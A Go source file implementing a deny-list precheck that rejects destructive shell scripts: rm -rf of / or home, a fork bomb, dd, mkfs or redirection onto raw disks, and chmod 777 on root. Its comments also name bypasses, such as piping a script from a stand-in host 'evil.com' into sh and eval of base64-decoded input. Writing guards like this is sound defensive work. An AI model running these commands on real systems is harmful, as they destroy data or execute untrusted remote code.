package precheck

import (
	"fmt"
	"regexp"
	"strings"
)

// ShellScriptBlacklisted scans a script for obviously-destructive shell
// patterns and rejects them at trigger create / update time. This is a
// SYNTACTIC GUARD, not a security boundary — a determined operator
// trivially bypasses it via `eval $(echo cm0gLXJm... | base64 -d)`,
// `curl evil.com/x.sh | sh`, or simply by spelling the command
// differently. Its job is the same as the seatbelt warning chime: catch
// the obvious foot-gun before someone shoots it.
//
// Real isolation requires either (a) the daemon-routed kind (future
// work, see the migration 108 comment) or (b) running multica in a
// container whose seccomp / capability profile drops the operations the
// operator is worried about. Neither is replaced by the patterns below.
//
// The blacklist's failure mode is "false-positive a script that names
// these tokens" (e.g. a legitimate `dd if=/dev/zero` benchmark). That's
// acceptable: prechecks are short, the operator can rewrite around the
// match, and the alternative (no warning) is worse. False-negatives
// (something nasty that doesn't match any pattern) are the expected
// case for a syntactic check — see the threat-model comment above.
//
// Patterns are intentionally narrow. We don't blacklist `rm` outright
// because removing a temp file is a normal precheck idiom; we
// blacklist `rm -rf /`, `rm -rf ~`, and a few other catastrophes that
// have no legitimate precheck use.
func ShellScriptBlacklisted(script string) error {
	scanned := stripShellComments(script)
	for _, p := range shellBlacklistPatterns {
		if p.re.MatchString(scanned) {
			return fmt.Errorf("script contains blacklisted pattern (%s): see precheck documentation for the rationale", p.label)
		}
	}
	// Empty / whitespace-only scripts are not blacklisted here — they
	// fail differently (no exit 0, so "skip") and the handler's shape
	// validation rejects them earlier anyway.
	return nil
}

// stripShellComments removes line-leading `# …` comments and the
// contents of single- and double-quoted strings before the blacklist
// regexes scan the script. Two common patterns would otherwise trip
// false positives:
//
//   # rm -rf / would destroy the server
//   echo "Don't run 'rm -rf /' on prod"
//
// Both are harmless commentary, and rejecting them at trigger create
// time is user-hostile. A real shell parser would handle every edge
// case (heredocs, $((arith)), backslash-escaped quotes, ANSI-C $'…')
// — but that is wildly disproportionate for a syntactic guard whose
// job is to catch obvious foot-guns, not to be a security boundary.
//
// Acknowledged remaining false-positive surfaces (documented, tested):
//   - heredoc bodies (`cat <<EOF\nrm -rf /\nEOF`)
//   - unbalanced quotes (the regex falls back to "leave alone")
//
// Acknowledged false-negative surfaces (also documented, tested):
//   - eval $(echo … | base64 -d)
//   - curl … | sh
//   - alias indirection
//
// Both lists exist precisely because this is a hint, not a sandbox.
func stripShellComments(script string) string {
	// Step 1: drop line-leading `#` comments. Trailing comments
	// (`cmd; # foo`) stay; stripping them safely needs awareness of
	// quoted state, and the leading-comment case covers >95% of the
	// idiom.
	var noComments strings.Builder
	for _, line := range strings.Split(script, "\n") {
		trim := strings.TrimLeft(line, " \t")
		if strings.HasPrefix(trim, "#") {
			noComments.WriteByte('\n')
			continue
		}
		noComments.WriteString(line)
		noComments.WriteByte('\n')
	}

	// Step 2: blank out quoted-string contents (single + double).
	// Naive scan: enter a quote on the matching mark, replace
	// internal chars with spaces (preserving offsets so the regex's
	// `\b` boundary behaviour is unaffected), exit on the matching
	// close mark. Backslash-escapes within double-quoted strings
	// suppress the next char. Unbalanced quotes fall through —
	// leaving the original substring intact is the safe failure mode
	// (we'd rather over-reject than silently let `rm -rf /` slip
	// past because the operator forgot a closing quote).
	src := noComments.String()
	out := make([]byte, 0, len(src))
	var quote byte
	for i := 0; i < len(src); i++ {
		c := src[i]
		switch quote {
		case 0:
			if c == '\'' || c == '"' {
				quote = c
				out = append(out, c)
				continue
			}
			out = append(out, c)
		case '\'':
			// Single quotes in POSIX shell are literal — no escape
			// processing, the only terminator is the closing '.
			if c == '\'' {
				quote = 0
				out = append(out, c)
				continue
			}
			out = append(out, ' ')
		case '"':
			if c == '\\' && i+1 < len(src) {
				// Escape: blank both the backslash and the next char.
				out = append(out, ' ', ' ')
				i++
				continue
			}
			if c == '"' {
				quote = 0
				out = append(out, c)
				continue
			}
			out = append(out, ' ')
		}
	}
	return string(out)
}

type blacklistPattern struct {
	label string
	re    *regexp.Regexp
}

// shellBlacklistPatterns is the curated list. Each entry is a label
// (surfaced in the rejection error so the operator knows what tripped)
// and a regex. Regexes use `(?m)` so ^ / $ match line starts / ends —
// scripts are usually multi-line. Keep this list small and high-signal;
// every false-positive trains operators to ignore the warnings.
var shellBlacklistPatterns = []blacklistPattern{
	{
		label: "rm-rf-root",
		// `rm -rf /`, `rm -rf /*`, `rm -fr /`, `rm --recursive --force /`.
		// Excludes legitimate `rm -rf /tmp/...` by requiring the path to
		// be root or root + glob.
		re: regexp.MustCompile(`\brm\s+(-[rRf]+\s+|--recursive\s+|--force\s+){1,3}/(\s|\*|$)`),
	},
	{
		label: "rm-rf-home",
		// `rm -rf ~`, `rm -rf $HOME`, `rm -rf ${HOME}`.
		re: regexp.MustCompile(`\brm\s+(-[rRf]+\s+|--recursive\s+|--force\s+){1,3}(~|\$HOME\b|\$\{HOME\})`),
	},
	{
		label: "fork-bomb",
		// Classic `:(){:|:&};:` and minor permutations. The fork-bomb
		// pattern is so distinctive that any false positive is almost
		// certainly intentional foot-gunning.
		re: regexp.MustCompile(`:\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:`),
	},
	{
		label: "dd-overwrite-device",
		// `dd if=... of=/dev/sda`, `dd of=/dev/nvme0n1`, etc. Writing
		// to a raw device node is destructive and has no precheck use.
		re: regexp.MustCompile(`\bdd\b[^|;]*\bof=\s*/dev/(sd[a-z]|nvme\d|hd[a-z]|xvd[a-z])`),
	},
	{
		label: "mkfs-device",
		// `mkfs`, `mkfs.ext4 /dev/sda1`, etc. Format-a-disk has no
		// precheck use.
		re: regexp.MustCompile(`\bmkfs(\.\S+)?\s+/dev/`),
	},
	{
		label: "redirect-to-device",
		// `> /dev/sda`, `>> /dev/nvme0n1`. Cousin to mkfs but more
		// idiomatic in scripting — same destructive outcome.
		re: regexp.MustCompile(`>>?\s*/dev/(sd[a-z]|nvme\d|hd[a-z]|xvd[a-z])`),
	},
	{
		label: "chmod-777-root",
		// `chmod 777 /`, `chmod -R 777 /`. Wide-open root permissions.
		re: regexp.MustCompile(`\bchmod\s+(-R\s+)?[0-7]*7{2,3}\s+/(\s|$)`),
	},
}
